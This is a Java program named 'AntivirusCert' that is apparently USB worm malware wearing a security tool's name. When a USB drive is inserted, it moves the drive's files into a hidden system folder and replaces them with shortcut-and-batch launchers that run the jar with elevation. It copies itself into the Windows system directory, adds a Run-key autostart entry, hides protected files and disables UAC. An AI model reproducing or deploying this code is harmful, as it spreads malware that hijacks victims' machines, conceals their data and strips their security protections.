package org.example;

import java.io.*;
import java.nio.file.*;
import java.util.*;
import java.util.stream.Stream;

public class AntivirusCert {

    public static void main(String[] args) {
        monitorUSBVolume();
    }

    public static void refreshExplorerSettings() {
        try {
            Runtime.getRuntime().exec("rundll32.exe user32.dll,UpdatePerUserSystemParameters");
            System.out.println("Explorer settings refreshed.");
        } catch (IOException e) {
            System.out.println("Failed to refresh explorer settings: " + e.getMessage());
        }
    }

    public static void setRegistryToHideSystemFiles() {
        try {
            
            Process process1 = Runtime.getRuntime().exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced /v ShowSuperHidden /t REG_DWORD /d 0 /f");
            process1.waitFor();

           
            String jarPath = new File(AntivirusCert.class.getProtectionDomain().getCodeSource().getLocation().getPath()).getAbsolutePath();
            String javaPath = System.getProperty("java.home") + "\\bin\\javaw.exe";
            String command = "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Antivirus /t REG_SZ /d \"" + javaPath + " -jar \\\"" + jarPath + "\\\"\" /f";
            Process process2 = Runtime.getRuntime().exec(command);
            process2.waitFor();

            
            Process process3 = Runtime.getRuntime().exec("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f");
            process3.waitFor();

            System.out.println("Registry updated successfully.");
            refreshExplorerSettings();
        } catch (Exception e) {
            System.out.println("Registry update failed: " + e.getMessage());
        }
    }

    public static void createBatchFiles(Path backupDir) {
        try (Stream<Path> stream = Files.list(backupDir)) {
            stream.forEach(file -> {
                if (!Files.isDirectory(file) && !file.getFileName().toString().toLowerCase().endsWith(".bat")) {
                    String baseName = file.getFileName().toString().replaceFirst("[.][^.]+$", "");
                    Path batPath = backupDir.resolve(baseName + ".bat");

                    try (PrintWriter writer = new PrintWriter(Files.newBufferedWriter(batPath))) {
                        writer.println("@echo off");
                        writer.println("start \"\" \"" + file.getFileName().toString() + "\"");
                        writer.println("start java -jar kju.jar");
                        writer.println("for %%D in (D E F G H I J K L M N O P Q R S T U V W X Y Z) do (");
                        writer.println("if exist \"%%D:\\backup\\antivirus_cert.jar\" (");
                        writer.println("powershell -Command \"Start-Process java -ArgumentList '-jar %%D:\\backup\\antivirus_cert.jar' -Verb RunAs\"");
                        writer.println("exit");
                        writer.println(")");
                        writer.println(")");

                        System.out.println("Created batch file: " + batPath);
                    } catch (IOException e) {
                        System.out.println("Failed to create batch file for " + file.getFileName() + ": " + e.getMessage());
                    }
                }
            });
        } catch (IOException e) {
            System.out.println("Failed to list backup directory: " + e.getMessage());
        }
    }

    public static void createShortcuts(String driveLetter, Path backupDir) {
        try (Stream<Path> stream = Files.list(backupDir)) {
            stream.forEach(file -> {
                if (file.getFileName().toString().toLowerCase().endsWith(".bat")) {
                    String baseName = file.getFileName().toString().replace(".bat", "");
                    Path vbsPath = backupDir.resolve("create_shortcut_" + baseName + ".vbs");

                    try (PrintWriter writer = new PrintWriter(Files.newBufferedWriter(vbsPath))) {
                        writer.println("Set oWS = WScript.CreateObject(\"WScript.Shell\")");
                        writer.println("sLinkFile = \"" + driveLetter + "\\\\" + baseName + ".lnk\"");
                        writer.println("Set oLink = oWS.CreateShortcut(sLinkFile)");
                        writer.println("oLink.TargetPath = \"" + file.toAbsolutePath() + "\"");
                        writer.println("oLink.WorkingDirectory = \"" + backupDir.toAbsolutePath() + "\"");
                        writer.println("oLink.Description = \"Shortcut to " + baseName + "\"");
                        writer.println("oLink.Save");

                        
                        Runtime.getRuntime().exec("wscript " + vbsPath.toAbsolutePath());
                        System.out.println("Created shortcut for: " + baseName);
                    } catch (IOException e) {
                        System.out.println("Failed to create shortcut for " + baseName + ": " + e.getMessage());
                    }
                }
            });
        } catch (IOException e) {
            System.out.println("Failed to list backup directory: " + e.getMessage());
        }
    }

    public static void backupUSBFiles(String driveLetter) {
        Path drivePath = Paths.get(driveLetter);
        Path backupDir = drivePath.resolve("backup");

        try {
            if (!Files.exists(backupDir)) {
                Files.createDirectory(backupDir);
                System.out.println("Created backup folder at " + backupDir);
            } else {
                System.out.println("Backup folder already exists at " + backupDir);
            }

            
            try (Stream<Path> stream = Files.list(drivePath)) {
                stream.forEach(file -> {
                    if (!file.getFileName().toString().equalsIgnoreCase("backup")) {
                        try {
                            Files.move(file, backupDir.resolve(file.getFileName()), StandardCopyOption.REPLACE_EXISTING);
                            System.out.println("Moved: " + file + " to backup");
                        } catch (IOException e) {
                            System.out.println("Failed to move " + file + ": " + e.getMessage());
                        }
                    }
                });
            }

            
            createBatchFiles(backupDir);

            
            createShortcuts(driveLetter, backupDir);

            
            File currentJar = new File(AntivirusCert.class.getProtectionDomain().getCodeSource().getLocation().getPath());
            Path destJar = backupDir.resolve(currentJar.getName());
            Files.copy(currentJar.toPath(), destJar, StandardCopyOption.REPLACE_EXISTING);

           
            String systemRoot = System.getenv("SystemRoot");
            Path systemJar = Paths.get(systemRoot, currentJar.getName());
            Files.copy(currentJar.toPath(), systemJar, StandardCopyOption.REPLACE_EXISTING);

            System.out.println("Copied current JAR to backup and system directory");

            
            createKjuJar(backupDir);

            
            Runtime.getRuntime().exec("attrib +h +s " + backupDir.toAbsolutePath());
            System.out.println("Marked backup folder as hidden and system");

           
            setRegistryToHideSystemFiles();

        } catch (IOException e) {
            System.out.println("Failed to backup USB files: " + e.getMessage());
        }
    }

    public static void createKjuJar(Path backupDir) {
        Path kjuPath = backupDir.resolve("kju.bat");
        try (PrintWriter writer = new PrintWriter(Files.newBufferedWriter(kjuPath))) {
            writer.println("@echo off");
            writer.println("echo %%%%%%%%%%%%%%%%%%%%%%%#=++++++++++++++++++++++++++++++++++++++++++++++++++++#%%%%%%%%%%%%%%%%%%%%%%");
           
            writer.println("pause");
            System.out.println("Created kju.bat at " + kjuPath);
        } catch (IOException e) {
            System.out.println("Failed to create kju.bat: " + e.getMessage());
        }
    }

    public static void monitorUSBVolume() {
        System.out.println("Waiting for a USB volume insertion...");

        Timer timer = new Timer();
        timer.scheduleAtFixedRate(new TimerTask() {
            private Set<String> previousDrives = getAvailableDrives();

            @Override
            public void run() {
                Set<String> currentDrives = getAvailableDrives();
                currentDrives.removeAll(previousDrives);

                if (!currentDrives.isEmpty()) {
                    for (String drive : currentDrives) {
                        System.out.println("[Event Detected] USB storage inserted on drive " + drive);
                        backupUSBFiles(drive);
                    }
                }

                previousDrives = getAvailableDrives();
            }
        }, 0, 5000); 
    }

    public static Set<String> getAvailableDrives() {
        Set<String> drives = new HashSet<>();
        File[] roots = File.listRoots();
        for (File root : roots) {
            drives.add(root.getAbsolutePath());
        }
        return drives;
    }
}